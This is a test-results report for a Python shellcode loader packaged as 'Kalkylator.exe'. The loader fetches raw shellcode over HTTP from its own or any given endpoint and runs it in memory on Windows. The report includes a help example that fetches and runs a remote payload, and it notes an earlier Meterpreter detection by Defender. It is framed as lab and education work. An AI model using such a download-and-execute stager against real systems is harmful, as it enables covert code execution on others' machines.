# Test results

Every result below comes from the command named next to it, run on the day that is stated. "Not verified" means exactly that: nobody has run it, or nobody reported it. Nothing is marked as passed unless it was run.

- [The owner's test in Windows, 2026-12-17](#the-owners-test-in-windows-2026-12-17)
- [2026-12-17 on GitHub: the program, the package and the Windows job](#2026-12-17-on-github-the-program-the-package-and-the-windows-job)
- [2026-12-17 on the Work-VM: the loader from the source](#2026-12-17-on-the-work-vm-the-loader-from-the-source)
- [History: the C programs](#history-the-c-programs)

## The owner's test in Windows, 2026-12-17

After the publication, on 2026-12-17, the owner tested `Kalkylator.exe` in Windows by hand and wrote (Swedish, verbatim):

> Nu funkar den som det ska. har testat den i windows.

In English: now it works as it should. I have tested it in Windows.

| Item | Value |
| --- | --- |
| Test | The owner's test: a manual test by hand, not an automated one |
| Date | 2026-12-17, after the publication |
| Program | `Kalkylator.exe` |
| Result | The program starts in Windows and works as it should: the course the documents describe. The window shows its lines, and Calculator opens, started by the shellcode that the loader fetched from the endpoint inside the program and ran in its own memory |
| Not reported | The version of Windows; what Microsoft Defender did with the program; the lines the window showed; the colours of the banner; the time the program took to start |

What the owner's test verifies:

- `Kalkylator.exe` starts in Windows and works as it should.
- The demo payload ran through the Python loader in the built program, and Calculator opened. From the source, `python loader.py` with the demo payload has not run on Windows.
- Still not run anywhere: `https`; an endpoint on another machine; a proxy; the lookup of `endpoint.txt` next to a real exe file (whether the owner's test had one is not reported).

The six bytes of the automated tests are harmless bytes, not the demo payload: they are below.

## 2026-12-17 on GitHub: the program, the package and the Windows job

### The build

| Item | Value |
| --- | --- |
| Workflow | `.github/workflows/build-exe.yml`, started by hand. It runs `build_exe.py`, which runs PyInstaller |
| Run | `50016209004`, on commit `4178437c78`, 2026-12-17, 09:02 to 09:03 UTC |
| Runner | GitHub Windows runner, `windows-2025` |
| Tools | Python 3.14.11, PyInstaller 6.22.3, requests 2.34.2 |
| Result | Success. The build took eleven seconds. The program was **not started** on the runner |

### The program

| Property | Value |
| --- | --- |
| File | `Kalkylator.exe`, in the folder `windows/` of the repository |
| Size | 13 194 016 bytes |
| SHA-256 | `9ed9db79a5ce0403960c10134b477a28a12337beb3c477ab3d30d3f4c6f97652`. The same value was computed on the runner (`Get-FileHash`) and on the Work-VM after the download |
| Format | `PE32+ executable (console) x86-64, for MS Windows`, subsystem Windows CUI: a console program |
| Signature | None: the file is not signed |
| Windows version | Expected to need Windows 10 or later, because Python 3.14 needs it. The version of Windows in the owner's test was not reported |
| Plain text of six characters or more in the file (`strings -n 6`) | `calc.exe` 0, the first bytes of the demo payload as hex text 0, `python-requests` 0, `NorthDetect` 0, `VirtualAlloc` 0, `VirtualProtect` 1, `CreateThread` 1. PyInstaller packs the Python code compressed, so the source is not plain text in the file. Where the two names of the kernel functions come from was not examined |

PyInstaller builds a different file each time: the same source gives the same program with another hash. Not measured here, because the program was built once.

### The package

| Item | Value |
| --- | --- |
| Package | `dist/northdetect-loader-0.2.0-win64.zip`, made with `make_release.py` on the Work-VM on 2026-12-17 |
| Size | 12 977 253 bytes |
| SHA-256 | `63b2dea5f2c06c744956a9545866010626a2b67aa7a90399909ef9236f538542` |
| `Kalkylator.exe` | 13 194 016 B |
| `Readme.txt` | 1 700 B, SHA-256 `a45618864a445b070578e37231f73e78affc72086091baf68186462f2780989b` |
| `SHA256SUMS` | 158 B |
| Check | The package was unpacked and checked: `sha256sum -c SHA256SUMS` gives `Kalkylator.exe: OK` and `Readme.txt: OK` |
| Where it is | The release `v0.2.0` holds the package. The folder `windows/` of the repository holds the same three files, so the ZIP under **Code → Download ZIP** holds them too |
| Checked from outside | On 2026-12-17 the ZIP under **Code → Download ZIP** (13 094 351 bytes) and the package of the release were downloaded without an account. The ZIP holds `windows/` with the three files, and `sha256sum -c SHA256SUMS` gave two times `OK`. The package gave its SHA-256, and `sha256sum -c SHA256SUMS` two times `OK` |

### The tests: the Windows job

| Item | Value |
| --- | --- |
| Workflow | `.github/workflows/tests.yml`, started twice by a push on 2026-12-17 |
| Runs | `50016128126`, started by the push of `4178437c78`, and `50021005106`, started by the push of `e3c78b813e` |
| Windows job | `windows-2025`: **passed** in both runs, every step green: `39 passed, 3 skipped in 10.26s` (run `50016128126`, job `154177587805`, pytest 9.1.1, requests 2.34.2) and `39 passed, 3 skipped in 12.06s` (run `50021005106`): exactly the expected numbers |
| Skipped on Windows | `test_main_refuses_other_systems_than_64_bit_windows`, `test_run_refuses_other_systems_than_windows` and `test_main_serves_and_fetches_on_its_own_then_says_what_stops_it` (it would run the demo payload) |
| Linux job | `ubuntu-2025` in the first run: stayed in GitHub's queue for fourteen minutes and was cancelled. `ubuntu-latest` in the second: **passed**, `41 passed, 1 skipped in 8.53s`, the same numbers as on the Work-VM |
| Defender | Not read by this workflow |

The four tests that run six harmless bytes in memory, `mov eax, 42; ret`, passed on Windows:

| Test | What it shows |
| --- | --- |
| `test_run_executes_bytes_in_memory_on_windows` | `run()` gave the thread's exit code 42: **the five memory steps through `ctypes` work on Windows** |
| `test_main_serves_a_payload_of_ones_own` | `main()` with `--payload` serves the file on its own endpoint, fetches it and runs the bytes: exit code 0 and `The payload thread has ended with code 42` |
| `test_main_asks_the_address_it_is_given` | `main()` with an address asks that one and runs the bytes it gets: exit code 0 and the same line |
| `test_the_script_runs_from_any_folder` | `loader.py`, started as a script from another folder: exit code 0 and the same line |

So this is verified on Windows, on the GitHub runner (Windows Server 2025), from the source: the loader serves a payload on its own endpoint, fetches it with `requests`, and `run()` executes six harmless bytes in its own memory and returns the exit code of the thread; `main()` with `--payload`, with an address, and as a script from another folder; 39 tests passed, 3 skipped.

After the first run the workflow got `ubuntu-latest`, and it starts nothing on a push that changes documents only. The second run, `50021005106`, passed on both systems.

### Not verified

- **Defender**: what it did with the program in the owner's test is not reported, and it is not tested on the Python loader, on `Kalkylator.exe` or on the package. The only observation is `Trojan:Win64/Meterpreter.E` on the C programs, 2026-12-06. The exclusion commands of the project's instructions were not re-verified.
- The version of Windows in the owner's test, the lines the window showed and the time the program took to start: not reported. The owner's report is one sentence.
- The colours of the banner on Windows: not reported by the owner, and not seen.
- `https`, an endpoint on another machine, a proxy: not run.
- `python loader.py` with the demo payload from the source on Windows: not run. The owner tested the exe file.
- When another program already listens on `127.0.0.1:8000`, the loader asks whatever answers there: the refusal of `start_endpoint()` is tested, the fetch from another program there is not.
- The lookup of `endpoint.txt` next to a real exe file: not reported by the owner, so not verified.

What remains is in the [Windows checklist](test-matrix.md#windows-checklist) of test-matrix.md.

## 2026-12-17 on the Work-VM: the loader from the source

### Environment

| Item | Value |
| --- | --- |
| Linux | Kali Work-VM, kernel `7.2.15+kali-amd64`, x86_64 |
| Python | 3.14.10. The code needs Python 3.10 or later; no older version was tried |
| requests | 2.34.2 |
| pytest | 9.1.1 |
| Windows | Nothing was run on Windows here. The Windows results are from the GitHub runner and from the owner's test, above |

### The automated tests

Command, run in the project folder: `python3 -m pytest -q`

Result: **41 passed, 1 skipped in 8.86 s** (42 tests). The skipped test is `test_run_executes_bytes_in_memory_on_windows`: it needs Windows, and it passed there on the GitHub runner. What each test checks is in [test-matrix.md](test-matrix.md).

| File | Tests | Result |
| --- | --- | --- |
| `tests/test_loader.py` | 31 | 30 passed, 1 skipped |
| `tests/test_identity.py` | 4 | Passed |
| `tests/test_make_release.py` | 4 | Passed |
| `tests/test_build_exe.py` | 3 | Passed |
| All | 42 | 41 passed, 1 skipped |

What the suite shows, all on Linux:

- **The endpoint inside the loader and the fetch, which the teacher's addition is about.** The demo payload in `loader.py` is the approved one: 296 bytes with the SHA-256 `8aa47dcf594680ceb9f7e68d8468065109f4b75388d884949a1568675a9b72b2`. The loader fetches it from the endpoint of `loader.py` and gets the same bytes; the endpoint logged `python-requests/`, so the request came from `requests`. The endpoint answers JSON, 404 elsewhere, and logs every request with the User-Agent. Eight answers without a payload and three addresses are refused with their own line.
- **The address and the endpoint inside the program.** The address is the argument, or the first line of `endpoint.txt` (with Notepad's mark and Windows line ends), and falls back to the endpoint inside the program when there is no `endpoint.txt`. An empty file is reported. `endpoint.txt` is looked up next to the exe file when the loader is built (`sys.frozen` is set in the test). `start_endpoint()` serves a payload on a free port and gives up when the address is taken.
- **`main()`.** With nothing it serves and fetches on its own and prints the five lines in their order. With `--payload` it serves that file and fetches it. With an address it asks that one and not the endpoint inside. A payload file that cannot be read gives its line. The script runs from any folder and prints its lines.
- **Bytes that run in memory.** Always the six harmless bytes `mov eax, 42; ret`. On Windows four tests run them: `test_run_executes_bytes_in_memory_on_windows`, `test_main_serves_a_payload_of_ones_own`, `test_main_asks_the_address_it_is_given` and `test_the_script_runs_from_any_folder`. On Linux `run()` stops before the memory steps. The four passed on the GitHub Windows runner on 2026-12-17. The demo payload is never run by a test: it is fetched over HTTP on the loopback address and compared as bytes.
- **The rest.** The banner is the approved art, one line in a narrow terminal, coloured only in a terminal that allows it. The package holds the program and its checksums, and names the program that is missing. The build script shows the end of PyInstaller's output when it fails and refuses other systems than 64-bit Windows.

### The runs by hand on Linux

| Command | Output | Exit code |
| --- | --- | --- |
| `python3 loader.py`, with no argument and no `endpoint.txt` beside it, run twice in a row | The banner, then the five lines below, in both runs | 1 |
| `python3 loader.py http://127.0.0.1:9/payload`, where nothing listens | The banner, then the three lines below | 1 |
| `python3 loader.py --payload finns-inte.bin` | The banner, then `[FAIL ] The payload file can not be read: finns-inte.bin` | 1 |
| `python3 loader.py --version` | `loader.py 0.2.0`. In the built program the name is expected to be `Kalkylator.exe 0.2.0`, because argparse takes the name of the program: not reported by the owner | 0 |
| `python3 loader.py --help` | The help menu below | 0 |
| `python3 build_exe.py` | `[FAIL ] Run this on 64-bit Windows: PyInstaller builds only for the system it runs on.` | 1 |
| `python3 make_release.py`, before the program was in `windows/` | `[FAIL ] Missing in windows: Kalkylator.exe. Build the program on 64-bit Windows first: python build_exe.py` | 1 |

The banner is printed at every start: 13 lines of art, with no empty line after them, so the next line comes directly after `v0.2.0 | (c) 2026 ...`. In a terminal on Linux the rose is dark green, LOADER and the version turquoise, NORTHDETECT white and the tagline grey-blue. The colours on Windows were not reported by the owner.

With no argument and no `endpoint.txt`, both runs:

```
[ OK  ] Endpoint http://127.0.0.1:8000/payload serves 296 bytes
[INFO ] GET http://127.0.0.1:8000/payload
[INFO ] 127.0.0.1 GET /payload 200 python-requests/2.34.2
[ OK  ] Payload from the endpoint: 296 bytes
[FAIL ] The loader runs on 64-bit Windows only.
```

The five lines in their order: the endpoint's line, the request, the endpoint's line for the request, the payload, and on Linux the refusal of `run()`. On Windows the last line is expected to be (the owner's test did not report the lines of the window):

```
[ OK  ] The payload thread has ended with code 0
```

and Calculator open. The exit code of the thread is whatever the shellcode leaves; `0` is not promised.

With an address where nothing listens:

```
[ OK  ] Endpoint http://127.0.0.1:8000/payload serves 296 bytes
[INFO ] GET http://127.0.0.1:9/payload
[FAIL ] No endpoint answers at http://127.0.0.1:9/payload
```

`python3 loader.py --help` at 80 characters:

```
usage: loader.py [-h] [--payload PAYLOAD] [--version] [address]

       N
       |
   \   |   /       N  O  R  T  H  D  E  T  E  C  T
    \  |  /
     \ | /         #      ###   ###  ####  ##### ####
   ---\|/---       #     #   # #   # #   # #     #   #
       o           #     #   # ##### #   # ####  ####
   ---/|\---       #     #   # #   # #   # #     #  #
     / | \         #####  ###  #   # ####  ##### #   #
    /  |  \
   /   |   \       Windows loader - isolated lab only
       |
       S           v0.2.0 | (c) 2026 Jennie Söderlund Lärkfors

NorthDetect Loader is a loader for education, security research and lab
testing with written permission. It serves the demo payload on an endpoint
inside the program, fetches it from there with the library requests, or from
any endpoint whose address is given, and runs the bytes in its own memory on
64-bit Windows. The demo payload opens Calculator and nothing else.

positional arguments:
  address            any http:// or https:// address that answers with JSON;
                     without it, the first line of endpoint.txt next to the
                     program, else the endpoint inside the program

options:
  -h, --help         show this help message and exit
  --payload PAYLOAD  raw shellcode in a .bin file that the endpoint inside the
                     program serves, for an isolated lab only. Without it the
                     demo payload is served
  --version          show program's version number and exit

examples:
  python loader.py  # the endpoint inside the program, else endpoint.txt
  python loader.py http://10.0.0.5:8000/payload  # any endpoint with JSON
```

### The request as the endpoint received it

Observed on 2026-12-16 with requests 2.34.2, and unchanged on 2026-12-17:

```
Host: 127.0.0.1:45965
User-Agent: python-requests/2.34.2
Accept-Encoding: gzip, deflate, br, zstd
Accept: */*
Connection: keep-alive
```

One `GET`. No body, no cookie, no name, nothing of the computer. `requests` reads the proxy settings of the environment (`HTTP_PROXY`, `HTTPS_PROXY`, `NO_PROXY`); nothing was tested with a proxy.

The answer: status 200, `Content-Type: application/json; charset=utf-8`:

```
{"payload": "<the 296 bytes of the demo payload in base64>"}
```

### The failure lines

All observed on Linux. `[INFO ]` goes to standard output, `[FAIL ]` to the error output.

| Situation | Lines | Exit code |
| --- | --- | --- |
| Address without `http://` or `https://` | the line of the endpoint, then `[INFO ] GET <address>`, then `[FAIL ] Not a valid http:// or https:// address: <address>` | 1 |
| Nothing listens at the address given | the line of the endpoint, `[INFO ] GET <address>`, then `[FAIL ] No endpoint answers at <address>` | 1 |
| Other path on an endpoint | `[FAIL ] The endpoint answers with status 404, not 200` (any other status than 200 is named) | 1 |
| Answer that is not JSON | `[FAIL ] The answer is not JSON` | 1 |
| JSON without the field `payload` as text | `[FAIL ] The JSON has no field "payload" with text` | 1 |
| Field is not base64 | `[FAIL ] The field "payload" is not base64` | 1 |
| Field is empty | `[FAIL ] The field "payload" is empty` | 1 |
| `endpoint.txt` exists but is empty | `[FAIL ] endpoint.txt is empty: write the address on one line` | 1 |
| Certificate that the computer does not trust | `[FAIL ] The certificate of <address> is not trusted by this computer` | 1 |
| Other error from `requests` | `[FAIL ] requests could not get <address>: <the text of requests>` | 1 |
| `--payload` names a file that cannot be read | `[FAIL ] The payload file can not be read: <path>` | 1 |

There is no failure for "no argument and no `endpoint.txt`": that is the normal case, and the endpoint inside the program is asked.

What is not verified is in the [list above](#not-verified).

## History: the C programs

The results of the C programs of 2026-12-06 to 2026-12-16 are in the git history: `docs/test-results.md` at commit `830290c`. Two facts of them still matter:

- **2026-12-15, the owner's test of the C programs.** The owner started the two C demonstration programs on a Windows machine, and both opened Calculator: the demo payload works on Windows, and the five memory steps work in C. Since 2026-12-17 the same payload has run through the Python loader too, in the owner's test with `Kalkylator.exe`.
- **2026-12-06, Defender.** Defender found `Trojan:Win64/Meterpreter.E` on `loader.exe` and the release of 0.1.0, both C programs. That says nothing about the Python loader.
